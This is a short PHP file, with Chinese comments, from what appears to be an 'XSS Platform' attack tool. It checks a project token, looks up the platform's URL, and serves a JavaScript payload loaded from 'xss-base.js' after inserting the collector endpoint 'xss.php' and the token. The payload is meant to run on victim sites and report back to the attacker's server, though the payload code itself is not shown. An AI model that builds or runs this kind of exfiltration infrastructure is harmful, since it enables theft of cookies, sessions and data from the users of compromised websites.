<?php
// 设置内容类型为JavaScript
header('Content-Type: application/javascript');

// 引入配置文件
require_once '../../../config/config.php';

// 引入必要的类
require_once '../../../classes/Database.php';
require_once '../../../classes/Project.php';

// 获取token参数
if(!isset($_GET['token']) || empty($_GET['token'])) {
    echo "console.error('XSS Platform: Invalid token');";
    exit;
}

$token = $_GET['token'];

// 获取项目信息
$projectModel = new Project();
$project = $projectModel->getProjectByToken($token);

if(!$project) {
    echo "console.error('XSS Platform: Project not found');";
    exit;
}

// 获取站点URL
$db = new Database();
$db->query('SELECT setting_value FROM settings WHERE setting_key = "site_url"');
$result = $db->single();
$siteUrl = $result ? $result['setting_value'] : '';

if(!$siteUrl) {
    $siteUrl = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]";
}

// 构建XSS处理器URL
$endpointUrl = $siteUrl . '/xss.php';

// 读取基础XSS脚本
$baseScript = file_get_contents('../../assets/js/xss-base.js');

// 替换占位符
$script = str_replace('{{ENDPOINT_URL}}', $endpointUrl, $baseScript);
$script = str_replace('{{PROJECT_TOKEN}}', $token, $script);

// 输出脚本
echo $script;